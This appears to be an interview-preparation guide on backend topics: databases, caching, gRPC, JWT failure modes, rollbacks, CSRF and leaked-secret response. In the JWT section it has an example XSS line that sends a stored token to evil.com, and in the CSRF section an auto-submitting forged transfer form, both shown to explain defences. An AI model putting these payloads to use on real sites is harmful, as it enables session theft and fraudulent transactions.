# Level 1: Interview Questions and Answers

## Database Questions

### Q1: When would you choose MongoDB over PostgreSQL?

**Short Answer:**
MongoDB excels when you have document-shaped data with varying schemas, need horizontal write scaling, and don't require complex joins. PostgreSQL is better for relational data, complex queries, and strong consistency requirements.

**Deep Answer:**
The decision hinges on several factors:

**Choose MongoDB when:**
- Your data is naturally document-shaped (user profiles with varying fields, product catalogs where different products have different attributes)
- Your access patterns are known upfront and don't require ad-hoc joins
- You need to scale writes horizontally (MongoDB sharding is a first-class feature)
- Schema flexibility is valuable—your data model is evolving rapidly
- You're storing semi-structured data like event logs, sensor readings, or content management data

**Choose PostgreSQL when:**
- Data has clear relationships that you'll query across (orders + customers + products)
- You need ACID transactions spanning multiple tables
- You need complex queries with joins, aggregations, window functions
- Data integrity is paramount (financial systems, inventory)
- You want the flexibility to do ad-hoc analytics queries later

**Real example:** An e-commerce company might use:
- PostgreSQL for orders, payments, inventory (relational, transactional)
- MongoDB for product catalog (varying attributes per category)
- Neither is wrong—it's about matching the tool to the access pattern.

**Common Wrong Answers:**
- "MongoDB is faster" (Speed depends on access patterns, not the database type)
- "MongoDB is for unstructured data" (It's for semi-structured data; truly unstructured goes to blob storage)
- "PostgreSQL doesn't scale" (It scales vertically well and horizontally with effort; most companies never outgrow it)

**Follow-up Questions:**
- "How would you handle a feature that needs to join data across both databases?"
- "What happens to your MongoDB queries if the access pattern changes?"
- "How do you handle transactions that need to span multiple MongoDB documents?"

**Red Flags:**
- Candidate can't articulate specific trade-offs
- Says one is "better" without qualifying for what
- Hasn't considered operational complexity

---

### Q2: Explain what happens when you add an index to a production database with 100 million rows.

**Short Answer:**
Adding an index on a large table can lock the table for extended periods, blocking writes. In PostgreSQL, `CREATE INDEX CONCURRENTLY` builds the index without blocking writes, but takes longer and requires monitoring.

**Deep Answer:**

**Default CREATE INDEX behavior:**
```sql
CREATE INDEX idx_users_email ON users(email);
```
- Acquires an exclusive lock on the table
- Blocks all writes (inserts, updates, deletes) until complete
- On 100M rows, this could take minutes to hours
- Reads might still work but be slow due to lock contention

**Production-safe approach in PostgreSQL:**
```sql
CREATE INDEX CONCURRENTLY idx_users_email ON users(email);
```
- Scans the table twice instead of once
- First scan builds initial index structure
- Second scan catches changes made during first scan
- Takes longer total time but doesn't block writes
- Can fail if there's a deadlock or constraint violation—leaves invalid index that must be dropped and recreated

**Operational considerations:**
- Schedule during low-traffic periods
- Monitor disk I/O and query latency
- Have a rollback plan (drop the index if problems)
- Test on a production-size replica first
- Check if any queries will suddenly use the new index in unexpected ways (query plan changes)

**MySQL comparison:**
- In MySQL 8.0+, `ALTER TABLE ADD INDEX` is often online by default
- Still blocks some operations depending on index type
- `ALGORITHM=INPLACE, LOCK=NONE` for fully online

**Common Wrong Answers:**
- "Just add the index, it's fine" (Shows no production awareness)
- "Indexes are instant" (Not at scale)
- Not mentioning the locking behavior

**Follow-up Questions:**
- "The CONCURRENTLY index creation failed. What do you do?"
- "After adding the index, queries got slower. Why might this happen?"
- "How do you decide what to index?"

**Red Flags:**
- No awareness of lock implications
- Doesn't mention testing or rollback plans
- Can't explain why indexes might slow down writes

---

### Q3: Your database queries suddenly became slow after working fine for months. Walk through your debugging process.

**Short Answer:**
Check if data volume changed, run EXPLAIN ANALYZE on slow queries, verify statistics are up to date (ANALYZE), check for missing indexes, review recent schema or query changes, and examine database server resources (CPU, memory, connections).

**Deep Answer:**

**Step 1: Identify the slow queries**
```sql
-- PostgreSQL: Check pg_stat_statements
SELECT query, calls, mean_time, total_time
FROM pg_stat_statements
ORDER BY mean_time DESC
LIMIT 10;

-- Or check slow query log
```

**Step 2: Analyze query execution**
```sql
EXPLAIN (ANALYZE, BUFFERS, FORMAT TEXT) 
SELECT * FROM orders WHERE user_id = 123;

-- Look for:
-- - Seq Scan (full table scan) on large tables
-- - Actual rows vs. estimated rows (planner estimates)
-- - Buffers: shared read (disk I/O) vs shared hit (cache)
```

**Step 3: Check statistics freshness**
```sql
-- When was table last analyzed?
SELECT relname, last_analyze, last_autoanalyze 
FROM pg_stat_user_tables;

-- Update statistics
ANALYZE orders;
```

**Step 4: Check for common culprits**

| Symptom | Likely Cause |
|---------|--------------|
| Seq scan where index exists | Statistics stale, planner thinks index is slower |
| High disk I/O | Data outgrew buffer cache |
| Lock waits | Long-running transactions blocking others |
| Connection wait | Pool exhaustion |

**Step 5: Check infrastructure**
```bash
# Memory pressure
free -m

# Disk I/O
iostat -x 1

# CPU
top

# Database connections
SELECT count(*) FROM pg_stat_activity;
```

**Real-world causes I've seen:**
- Table grew 10x, statistics hadn't updated, planner made bad decisions
- Someone added a new feature with N+1 queries
- Nightly batch job started overlapping with peak traffic
- Index was dropped accidentally during migration
- Query returned results to application that weren't being used (over-fetching)

**Common Wrong Answers:**
- "Add more indexes" as first step
- "Restart the database" (doesn't solve root cause)
- Not mentioning EXPLAIN or query analysis
- Jumping to scaling solutions without diagnosis

**Follow-up Questions:**
- "EXPLAIN shows the query is using an index, but it's still slow. Why?"
- "You can't reproduce the slowness now. How do you investigate?"
- "The slow queries are from an ORM. How do you optimize?"

**Red Flags:**
- No systematic debugging approach
- Can't read EXPLAIN output
- Immediately suggests throwing hardware at the problem

---

## Caching Questions

### Q4: When should you NOT use Redis as a cache?

**Short Answer:**
Don't use Redis when you need strong consistency, when cache hit rate would be too low to justify the complexity, when the data is already fast to compute, or when you can't tolerate the operational overhead of another service.

**Deep Answer:**

**Don't cache when:**

**1. Consistency is critical**
```
User changes password → invalidate session cache
Race condition: old session still valid for TTL duration

For banking/financial operations, this window is unacceptable.
Cache introduces eventual consistency by design.
```

**2. Hit rate would be too low**
```
Cache hit rate = hits / (hits + misses)

If you're caching user-specific data with millions of users,
each entry might be accessed once before eviction.

10% hit rate means you're paying for Redis
but still hitting the database 90% of the time.
```

**3. Source is fast enough**
```python
# Bad caching - database is already fast
def get_user(id):
    cached = redis.get(f"user:{id}")  # Network round trip: 1ms
    if cached:
        return deserialize(cached)    # CPU: 0.5ms
    
    user = db.query("SELECT * FROM users WHERE id = ?", id)  # 2ms
    redis.setex(...)  # 1ms
    return user

# Total with cache miss: 4.5ms
# Total without cache: 2ms
# Only saves 1.5ms on cache hit, but adds complexity
```

**4. Data changes too frequently**
```
Product inventory during flash sale:
- Updates every second
- Cache is immediately stale
- Invalidation overhead higher than benefit
```

**5. Memory is constrained**
```
Redis stores everything in RAM.
If your dataset is larger than available memory,
eviction policies kick in unpredictably.
```

**6. You're adding premature complexity**
```
Single server, database queries are fine:
- Adding Redis is another service to operate
- Another failure mode
- Another thing to monitor
- Another thing developers need to understand
```

**Better alternatives sometimes:**
- Query optimization (indexes, query rewrite)
- Database query cache (if supported)
- Application-level memoization (single-request cache)
- Read replicas (for read scaling)

**Common Wrong Answers:**
- "Always use Redis, it's fast"
- "Redis can replace your database"
- Not considering operational complexity

**Follow-up Questions:**
- "Your Redis cache has 95% hit rate but users complain about stale data. What do you do?"
- "How would you measure if adding a cache is worth it?"
- "What happens if Redis goes down?"

**Red Flags:**
- Can't articulate when caching hurts
- Treats caching as free performance
- No mention of cache invalidation complexity

---

### Q5: Explain how a cache stampede happens and how to prevent it.

**Short Answer:**
Cache stampede occurs when a popular cached item expires, causing many concurrent requests to simultaneously hit the database. Prevent it with locking (one request fetches while others wait), probabilistic early refresh, or stale-while-revalidate patterns.

**Deep Answer:**

**The Stampede Scenario:**
```
Time 0:     Cache key "popular_product" expires
Time 0.01s: Request 1 finds cache empty → queries database
Time 0.01s: Request 2 finds cache empty → queries database
Time 0.01s: Request 3 finds cache empty → queries database
...
Time 0.01s: Request 500 finds cache empty → queries database

Database receives 500 identical queries simultaneously
Database slows down or crashes
All 500 requests timeout
More requests pile up
System cascades into failure
```

**Prevention Strategies:**

**1. Locking (Mutex)**
```python
def get_with_lock(key):
    value = cache.get(key)
    if value:
        return value
    
    lock_key = f"lock:{key}"
    if cache.setnx(lock_key, "1", ex=10):  # Got lock
        try:
            value = database.query(...)
            cache.set(key, value, ex=3600)
            return value
        finally:
            cache.delete(lock_key)
    else:
        # Another process is fetching; wait and retry
        time.sleep(0.1)
        return get_with_lock(key)  # Recursive retry
```

**Pros:** Only one database query
**Cons:** Other requests wait; adds latency to cache misses

**2. Probabilistic Early Refresh**
```python
import random
import math

def get_with_early_refresh(key, ttl=3600, beta=1.0):
    value, fetch_time, ttl_set = cache.get_with_metadata(key)
    if value is None:
        return fetch_and_cache(key, ttl)
    
    now = time.time()
    expiry = fetch_time + ttl_set
    remaining = expiry - now
    
    # Probability of refresh increases as expiry approaches
    # At remaining=0, probability=1
    # beta controls how aggressive early refresh is
    if remaining > 0:
        prob = math.exp(-remaining * beta / ttl)
        if random.random() < prob:
            # Refresh in background
            background_refresh(key)
    
    return value
```

**Pros:** Spreads refreshes over time
**Cons:** Some randomness in behavior; harder to reason about

**3. Stale-While-Revalidate**
```python
def get_with_stale(key, fresh_ttl=60, stale_ttl=300):
    data = cache.get(key)  # Returns value + timestamps
    if data is None:
        return fetch_and_cache(key, fresh_ttl, stale_ttl)
    
    value, cached_at = data
    now = time.time()
    age = now - cached_at
    
    if age < fresh_ttl:
        return value  # Fresh, return immediately
    elif age < stale_ttl:
        # Stale but usable - return immediately, refresh async
        trigger_async_refresh(key)
        return value
    else:
        # Too stale - must refresh synchronously
        return fetch_and_cache(key, fresh_ttl, stale_ttl)
```

**Pros:** Users always get fast response; staleness is bounded
**Cons:** Users see stale data during refresh window

**4. External Cache Warming**
```python
# Separate process that refreshes popular keys before expiry
def cache_warmer():
    popular_keys = get_keys_expiring_soon()
    for key in popular_keys:
        refresh_cache(key)
```

**Common Wrong Answers:**
- "Just set longer TTL" (delays problem, doesn't solve it)
- "Add more database capacity" (expensive; doesn't fix the spike pattern)
- Not understanding why concurrent requests are problematic

**Follow-up Questions:**
- "Your locking approach causes requests to wait. How do you handle timeouts?"
- "How would you implement background refresh in a stateless web server?"
- "The stampede crashed your database. How do you recover?"

**Red Flags:**
- Never heard of cache stampede
- Solutions that don't address concurrency
- No consideration of failure modes in the solution

---

## API Design Questions

### Q6: Why might you choose gRPC over REST for internal service communication?

**Short Answer:**
gRPC offers better performance through binary serialization (Protocol Buffers), built-in streaming support, strong typing with generated clients, and efficient multiplexing over HTTP/2. Choose it for high-throughput internal services where browser compatibility isn't required.

**Deep Answer:**

**gRPC Advantages:**

**1. Performance**
```
Protocol Buffers vs JSON:
- Binary format: smaller payload size (30-80% smaller)
- Faster serialization/deserialization
- No parsing ambiguity

HTTP/2 vs HTTP/1.1:
- Multiplexing: multiple requests over single connection
- Header compression
- No head-of-line blocking at HTTP level
```

**2. Strong Typing**
```protobuf
// user.proto
message GetUserRequest {
  string user_id = 1;
}

message User {
  string id = 1;
  string name = 2;
  string email = 3;
  repeated string roles = 4;
}

service UserService {
  rpc GetUser (GetUserRequest) returns (User);
}
```

Generated clients in Go, Java, Python, etc. provide:
- Compile-time type checking
- Auto-generated documentation
- IDE autocompletion
- No "did I spell the field name right?" bugs

**3. Streaming**
```protobuf
service DataService {
  // Client streaming
  rpc Upload(stream Chunk) returns (UploadStatus);
  
  // Server streaming
  rpc Download(FileRequest) returns (stream Chunk);
  
  // Bidirectional streaming
  rpc Chat(stream Message) returns (stream Message);
}
```

REST requires WebSocket or SSE for streaming; gRPC has it built in.

**4. Better tooling for microservices**
- Built-in deadlines/timeouts propagation
- Interceptors for cross-cutting concerns
- Load balancing at request level (not connection level)

**When REST is still better:**

| Factor | Choose REST |
|--------|-------------|
| Browser clients | REST (gRPC-Web adds complexity) |
| Public API | REST (widely understood) |
| Simple CRUD | REST (less setup overhead) |
| Human debugging | REST (JSON readable in logs) |
| Caching | REST (HTTP caching works naturally) |

**Real-world example:**
```
Public API Gateway → REST/JSON (browser/mobile compatible)
                  ↓
Internal services → gRPC (performance, type safety)
```

**Common Wrong Answers:**
- "gRPC is always faster" (depends on payload and patterns)
- "REST is outdated" (REST is fine for most use cases)
- Not mentioning browser limitations

**Follow-up Questions:**
- "How do you handle schema evolution in gRPC?"
- "Your gRPC service needs to be called from a browser. What do you do?"
- "How do you debug gRPC calls in production?"

**Red Flags:**
- Can't explain the actual technical benefits
- Advocates gRPC for public APIs without addressing browser issues
- Doesn't understand Protocol Buffers

---

## Authentication Questions

### Q7: How does JWT break in real production environments?

**Short Answer:**
JWT breaks when secrets are compromised (attackers forge tokens), when token revocation is needed but there's no blacklist, when tokens are too large, when clock skew causes premature expiry, or when tokens in localStorage get stolen via XSS.

**Deep Answer:**

**Failure Mode 1: Cannot Revoke Tokens**
```
Scenario: User account compromised, password changed
Problem: JWT is still valid until expiry
Reality: Attacker has 1 hour (or whatever expiry) to cause damage

Solutions:
- Short expiry (15 min) + refresh tokens
- Token blacklist (but defeats stateless benefit)
- Token versioning (user.token_version in JWT, compare with DB)
```

**Failure Mode 2: Secret Key Leaked**
```
Scenario: JWT_SECRET committed to git, found by attacker
Impact: Attacker can forge any token, become any user

Prevention:
- Secrets in environment variables
- Rotate secrets periodically
- Use asymmetric keys (RSA/ECDSA) for distributed verification
```

**Failure Mode 3: Algorithm Confusion**
```
Vulnerable code:
jwt.verify(token, secret, {algorithms: ['HS256', 'RS256', 'none']})

Attack: Attacker creates token with alg: 'none'
jwt.verify skips signature verification

Prevention:
- Explicitly whitelist expected algorithm
- jwt.verify(token, secret, {algorithms: ['HS256']})
```

**Failure Mode 4: Token Too Large**
```
Storing too much in JWT:
- Full user profile
- Permissions list
- Preferences

Problems:
- Exceeds cookie size limit (4KB)
- Every request carries this overhead
- Can't update without reissuing token

Best practice: Only store user ID and essential claims
```

**Failure Mode 5: XSS + localStorage**
```javascript
// Attacker's script injected via XSS:
fetch('https://evil.com/steal?' + localStorage.getItem('jwt'));

Mitigation:
- HttpOnly cookies (JS can't read)
- Aggressive CSP headers
- Input sanitization
```

**Failure Mode 6: Clock Skew**
```
Server A: 10:00:00 → issues token exp: 10:15:00
Server B: 10:02:00 → receives token, thinks expired at 10:13:00
User: "Why am I logged out?"

Mitigation:
- NTP synchronization on all servers
- Small leeway in verification (30-60 seconds)
```

**Failure Mode 7: Token Replay**
```
Scenario: Attacker intercepts valid token
Problem: Can reuse token until expiry

Mitigation:
- Short expiry
- One-time use tokens for sensitive operations
- Bind token to IP/fingerprint (careful: breaks legitimate users)
```

**Common Wrong Answers:**
- "JWT is secure because it's signed"
- "Just use long expiry for convenience"
- Not aware of XSS implications with localStorage

**Follow-up Questions:**
- "User changes password. How do you invalidate all their existing sessions?"
- "How would you implement 'log out from all devices'?"
- "Your JWT secret was leaked. Walk through your response."

**Red Flags:**
- Doesn't understand stateless limitations
- Can't articulate any failure modes
- Stores sensitive data in JWT payload

---

## Deployment Questions

### Q8: Your deployment broke production. Walk through your immediate response and rollback process.

**Short Answer:**
Immediately roll back to the previous version using your deployment tool (git revert, container image tag switch, or feature flag), notify stakeholders, then investigate root cause without the pressure of an ongoing outage. Never debug in production while users are impacted.

**Deep Answer:**

**Phase 1: Detection (0-2 minutes)**
```
Signals something is wrong:
- Monitoring alerts fire
- Error rate spikes
- User complaints arrive
- Health checks fail

Verify it's deployment-related:
- Did deployment just happen?
- Which services were deployed?
- What was changed?
```

**Phase 2: Decision (2-5 minutes)**
```
Quick assessment:
- Is the issue affecting users? → Immediate rollback
- Is it contained to non-critical feature? → Maybe hotfix
- Is rollback safe (database migrations)? → Check before rolling back

Default bias: Roll back first, investigate later
The instinct to "fix forward" often makes things worse
```

**Phase 3: Rollback (5-15 minutes)**
```bash
# Option 1: Git-based
git revert HEAD
git push origin main
./deploy.sh

# Option 2: Container/image-based
kubectl set image deployment/myapp myapp=myapp:v1.2.3-previous

# Option 3: Feature flag
disable_feature('new_checkout_flow')

# Option 4: Blue-green / Canary
switch_traffic_to('blue')  # Previous stable version
```

**Phase 4: Verify (15-20 minutes)**
```
Confirm rollback successful:
- Error rates returning to baseline
- Health checks passing
- Manual smoke tests
- User reports subsiding
```

**Phase 5: Communicate**
```
Internal:
- "#incidents" channel: "Production incident - rolled back v1.2.4"
- Timeline of events
- Current status

External (if user-facing):
- Status page update
- Customer support briefed
```

**Phase 6: Post-incident (after hours/days)**
```
Without time pressure, investigate:
- Root cause analysis
- Why did it get past testing?
- What monitoring failed to catch it?
- How to prevent recurrence?
- Update runbooks
```

**Rollback Complications:**

**Database migrations:**
```
Scenario: Deployment ran migration that dropped column
Rollback: Old code expects column that no longer exists

Prevention:
- Separate deploy from migration
- Make migrations backward-compatible
- Two-phase migrations: add new → deploy → migrate data → remove old
```

**Stateful changes:**
```
Scenario: New code wrote data in new format
Rollback: Old code can't read new format data

Prevention:
- Version your data formats
- New code reads old + new, writes new
- Only remove old format support after full migration
```

**Common Wrong Answers:**
- "I would look at the logs and fix the bug" (too slow when users are affected)
- "We would never have this happen because we have tests" (overconfidence)
- No mention of rollback strategy

**Follow-up Questions:**
- "Your rollback also broke. Now what?"
- "The deployment included a database migration. How does that change your approach?"
- "How do you ensure deployments are rollback-safe?"

**Red Flags:**
- No practiced rollback procedure
- First instinct is to debug rather than restore service
- Hasn't thought about database migration rollback

---

## Security Questions

### Q9: Walk through a CSRF attack and how you'd prevent it.

**Short Answer:**
CSRF tricks authenticated users into making unintended requests by exploiting automatic cookie inclusion. Prevent it with CSRF tokens (unique per session, validated on server), SameSite cookies, and checking Origin/Referer headers.

**Deep Answer:**

**Attack Walkthrough:**
```
1. User logs into bank.com
   Browser stores session cookie: session=abc123

2. User visits attacker's site: evil.com
   evil.com contains:
   <img src="https://bank.com/transfer?to=attacker&amount=10000">
   
   Or more sophisticated:
   <form action="https://bank.com/transfer" method="POST" id="hack">
     <input name="to" value="attacker">
     <input name="amount" value="10000">
   </form>
   <script>document.getElementById('hack').submit();</script>

3. Browser makes request to bank.com
   Automatically includes session cookie (cookies are always sent!)
   
4. bank.com sees valid session, processes transfer
   Money gone.
```

**Why This Works:**
```
Cookies are sent automatically on every request to their domain
Browser doesn't distinguish between:
- User clicking a link on bank.com
- Attacker's page triggering a request to bank.com

The cookie policy is: "same destination domain" not "same origin site"
```

**Prevention 1: CSRF Tokens**
```html
<!-- Server generates unique token, stores in session -->
<form action="/transfer" method="POST">
  <input type="hidden" name="csrf_token" value="random_token_abc123">
  <input name="to" value="">
  <input name="amount" value="">
  <button>Transfer</button>
</form>
```

```python
# Server validates token
def transfer():
    if request.form['csrf_token'] != session['csrf_token']:
        return "Invalid CSRF token", 403
    # Process transfer
```

**Why it works:** Attacker doesn't know the token value (it's not in a cookie, it's in the form). They can't read it from bank.com (same-origin policy), so they can't include it in their malicious request.

**Prevention 2: SameSite Cookies**
```http
Set-Cookie: session=abc123; SameSite=Strict; Secure; HttpOnly
```

`SameSite=Strict`: Cookie only sent on same-site requests
- bank.com → bank.com: Cookie sent
- evil.com → bank.com: Cookie NOT sent

`SameSite=Lax`: Cookie sent on top-level navigation (clicking links) but not embedded requests

**Prevention 3: Check Origin Header**
```python
def transfer():
    origin = request.headers.get('Origin')
    if origin and origin not in ALLOWED_ORIGINS:
        return "Invalid origin", 403
```

**Note:** Origin header can be absent in some cases; use as defense-in-depth, not sole protection.

**Prevention 4: Custom Headers**
```javascript
fetch('/api/transfer', {
  method: 'POST',
  headers: {
    'X-Requested-With': 'XMLHttpRequest'  // Custom header
  },
  body: JSON.stringify(data)
});
```

Browsers don't send custom headers in simple cross-origin requests. If server requires this header, cross-origin form submissions fail.

**Common Wrong Answers:**
- "HTTPS prevents CSRF" (HTTPS encrypts, doesn't prevent the attack)
- "Just check if user is logged in" (they are logged in, that's the problem)
- Confusing CSRF with XSS

**Follow-up Questions:**
- "You're building a public API. Do you need CSRF protection?"
- "How does CSRF protection work with a SPA + API architecture?"
- "A request with GET method shouldn't need CSRF protection. Why?"

**Red Flags:**
- Confuses CSRF with other attacks
- Doesn't understand why cookies are the problem
- Thinks HTTPS solves it

---

### Q10: Your application's JWT secret key was committed to a public GitHub repository. What's your response plan?

**Short Answer:**
Immediately rotate the secret key, invalidating all existing tokens and forcing re-authentication. Remove the secret from git history, audit for unauthorized access during exposure window, notify affected users if data access is suspected, and implement secrets management to prevent recurrence.

**Deep Answer:**

**Immediate Response (0-30 minutes):**

```
1. ROTATE SECRET IMMEDIATELY
   - Don't wait to assess impact
   - Generate new secret
   - Deploy to all services
   - All existing JWTs instantly invalid
   - Users must re-login
```

```python
# Before (exposed):
JWT_SECRET = "exposed_secret_abc123"

# After (rotate):
JWT_SECRET = os.environ.get('JWT_SECRET')  # New secret from secrets manager
```

```
2. REVOKE EXPOSED SECRET
   - Even after rotation, remove from repo
   - GitHub: Contact security@github.com for history purge
   - Or: git filter-branch to remove from history
   - Force push (requires team coordination)
```

**Assessment (30 min - 2 hours):**

```
3. DETERMINE EXPOSURE WINDOW
   - When was secret committed?
   - When was it discovered?
   - How long was repo public?
   - Did any bots/scrapers index it? (GitHub secret scanning alerts)

4. AUDIT ACCESS LOGS
   - Any suspicious API activity during window?
   - Unusual login patterns?
   - Data access from unexpected IPs?
   - Focus on sensitive operations
```

**Remediation (2-24 hours):**

```
5. NOTIFY IF NECESSARY
   - If evidence of unauthorized access: notify affected users
   - Regulatory requirements may mandate disclosure
   - Err on side of transparency

6. ROOT CAUSE ANALYSIS
   - How did secret end up in code?
   - Why wasn't it caught in code review?
   - Are there other secrets in the repo?
```

**Prevention:**

```
7. IMPLEMENT SECRETS MANAGEMENT
   - Environment variables (minimum)
   - Secrets manager (AWS Secrets Manager, HashiCorp Vault)
   - Never secrets in code, even for "local development"

8. ADD GUARDRAILS
   - Pre-commit hooks: detect secrets before commit
   - CI/CD checks: scan for secrets in PRs
   - GitHub secret scanning: alerts on push
   
   Tools:
   - git-secrets
   - truffleHog
   - detect-secrets
```

```bash
# Example: git-secrets setup
git secrets --install
git secrets --register-aws  # Blocks AWS keys
# Custom pattern for JWT secrets:
git secrets --add 'JWT_SECRET\s*=\s*["\'][^"\']+["\']'
```

**Communication Template:**
```
INTERNAL INCIDENT NOTIFICATION

Severity: High
Status: Mitigated

What happened:
JWT secret key was exposed in public GitHub repository for approximately [X hours/days].

Impact:
All user sessions invalidated. Users required to re-login.
Audit found [no evidence / evidence] of unauthorized access.

Actions taken:
1. Secret rotated at [time]
2. Git history cleaned at [time]
3. Access logs reviewed - [findings]

Preventive measures:
1. Implementing pre-commit secret scanning
2. Moving all secrets to [secrets manager]
3. Adding CI/CD secret detection
```

**Common Wrong Answers:**
- "Just delete the commit" (doesn't remove from git history)
- "No one probably noticed" (bots scan for this constantly)
- Not forcing immediate re-authentication

**Follow-up Questions:**
- "How do you balance user inconvenience (forced re-login) against security?"
- "What if you can't force everyone to re-login (mobile app with cached tokens)?"
- "How would you design the system differently to make rotation easier?"

**Red Flags:**
- Underestimates urgency
- Doesn't think about exposure window assessment
- No plan for preventing recurrence

---

## General Questions

### Q11: Describe a technical decision you made that you later realized was wrong. What did you learn?

**Short Answer:**
[This requires a personal example, but here's a framework]

A strong answer includes: the context and constraints at the time, the decision made and why it seemed right, how you discovered it was wrong, the concrete impact, and the generalizable lesson learned.

**Deep Answer Framework:**

**Strong Answer Structure:**
```
1. CONTEXT
   "We were building [X] with [constraints: timeline, team size, scale expectations]"

2. DECISION
   "I chose [technology/architecture/approach] because [reasoning that seemed sound]"

3. DISCOVERY
   "We discovered the problem when [concrete event]. 
    Specifically, [measurable impact]."

4. OWNERSHIP
   "In retrospect, I should have [specific thing you'd do differently].
    The warning signs were [things you now recognize you missed]."

5. LESSON
   "What I learned: [generalizable principle that you now apply]"
```

**Example Answer:**
```
"Early in a startup, I chose MongoDB for everything because 
'documents are flexible and we're iterating fast.' 

This was fine for user profiles, but we also stored orders and 
inventory in MongoDB. When we needed to run a report joining 
customers, orders, and products, we discovered we'd built a 
relational system in a document database. Queries were complex 
aggregations that took minutes and were hard to maintain.

The fix required a three-month migration to PostgreSQL for 
transactional data while keeping MongoDB for truly document-shaped data.

What I learned: Database choice should be driven by access patterns, 
not flexibility preferences. I now ask 'what queries will we run?' 
before 'what will we store?' I also learned that using different 
databases for different use cases is fine—we don't need to pick one."
```

**What Interviewers Look For:**
- Self-awareness and honesty
- Ability to analyze past decisions
- Growth mindset (learning from mistakes)
- Technical depth in the reflection
- Not blaming others or circumstances

**Common Weak Answers:**
- "I can't think of any" (lack of self-reflection)
- Blaming the team, timeline, or management
- Surface-level mistake without real technical insight
- Lesson learned is too generic ("communication is important")

**Red Flags:**
- Defensive about past decisions
- Can't articulate what made it wrong
- Lesson is "do more research" without specifics
- Mistakes are always someone else's fault

---

### Q12: You're the tech lead on a new project. The team wants to use [hot new technology]. How do you evaluate the decision?

**Short Answer:**
Evaluate against actual requirements, not hype. Consider: Does it solve a real problem we have? What's the operational cost? What's the team's learning curve? What's the exit strategy if it doesn't work? Default to boring technology unless there's a compelling reason.

**Deep Answer:**

**Evaluation Framework:**

**1. Problem Fit**
```
Questions:
- What specific problem does this solve for us?
- Could we solve it with something we already know?
- Are we solving a problem we actually have, or one we might have?

Red flag: "It's better" without "better at [specific thing] for [our situation]"
```

**2. Maturity Assessment**
```
Check:
- Production usage at similar scale to ours?
- Active maintenance and community?
- Security track record?
- Quality of documentation?
- Third-party ecosystem (libraries, tools)?

Warning signs:
- Major version < 1.0
- "Breaking changes" in recent changelogs
- Questions on Stack Overflow go unanswered
- Only tutorials, no production war stories
```

**3. Operational Cost**
```
Consider:
- How do we deploy it?
- How do we monitor it?
- How do we debug it at 3 AM?
- Who has expertise? (Bus factor)
- What's the on-call burden?

Hidden costs:
- Team learning curve
- Integration with existing systems
- Testing infrastructure changes
- Documentation updates
```

**4. Reversibility**
```
Ask:
- What's the cost to migrate away if it doesn't work?
- Is this a one-way door or two-way door decision?
- Can we try it on a small, non-critical service first?

High reversibility = more willing to experiment
Low reversibility = need higher confidence
```

**5. Team Input**
```
Process:
- Why does the team want this? (Genuine improvement vs. resume-driven?)
- Who will own it? (Advocate must also operate)
- What's the learning plan?
- What do we stop doing to make time for this?
```

**Decision Framework:**
```
Score each factor 1-5:

Problem fit:           [X] 
Maturity:              [X]
Operational readiness: [X]
Reversibility:         [X]
Team alignment:        [X]

If total < 15: Default to existing/boring technology
If total 15-20: Pilot on non-critical system first
If total > 20: Consider for production use
```

**Example Application:**
```
Team wants: Kubernetes
Current state: 3 services on 2 VMs

Evaluation:
- Problem fit: 2/5 (we're not at scale where K8s helps)
- Maturity: 5/5 (battle-tested)
- Operational: 2/5 (no one knows K8s ops)
- Reversibility: 3/5 (can migrate back but painful)
- Team alignment: 4/5 (genuine interest)

Total: 16/25

Decision: Not now. Revisit when we have 10+ services
or clear scaling requirements. Offer K8s learning budget
for interested team members.
```

**Common Wrong Answers:**
- "We should always use the latest technology"
- "We should never use new technology"
- Making the decision alone without team input
- No framework for evaluation

**Follow-up Questions:**
- "The team is frustrated you rejected their proposal. How do you handle it?"
- "You approved a new technology and it caused production issues. What now?"
- "How do you balance innovation with stability?"

**Red Flags:**
- Decisions based on hype or resume building
- No consideration of operational burden
- Can't say no to team requests
- Can't say yes to reasonable innovation

---

## Rapid-Fire Questions

These are questions where you should have quick, confident answers:

**Q: What's the difference between authentication and authorization?**
A: Authentication = who are you (login). Authorization = what can you do (permissions).

**Q: When should you use POST vs PUT?**
A: POST creates new resources (non-idempotent). PUT replaces entire resource (idempotent).

**Q: What does a 503 status code mean?**
A: Service Unavailable. Server is temporarily unable to handle the request (overloaded, maintenance).

**Q: What's a race condition?**
A: Two operations that depend on timing, where different orderings produce different (often wrong) results.

**Q: What's the CAP theorem?**
A: Distributed systems can provide at most two of: Consistency, Availability, Partition tolerance. Since partitions happen, you choose between consistency and availability during failures.

**Q: What's N+1 query problem?**
A: Fetching a list of items (1 query) then fetching related data for each item individually (N queries). Solve with JOINs or eager loading.

**Q: What's the difference between encoding, encryption, and hashing?**
A: Encoding transforms format (reversible, no key). Encryption transforms with key (reversible with key). Hashing transforms to fixed output (irreversible).

**Q: What does ACID stand for?**
A: Atomicity (all or nothing), Consistency (valid state to valid state), Isolation (concurrent transactions don't interfere), Durability (committed = permanent).

---

## How to Use This Document

1. **Practice articulation:** Don't just read—say answers out loud
2. **Prepare your own examples:** Every framework answer needs your personal story
3. **Understand the "why":** If you can't explain why an answer is right, you don't know it
4. **Anticipate follow-ups:** Interviewers probe depth; think two questions ahead
5. **Embrace "I don't know":** Better than wrong with confidence
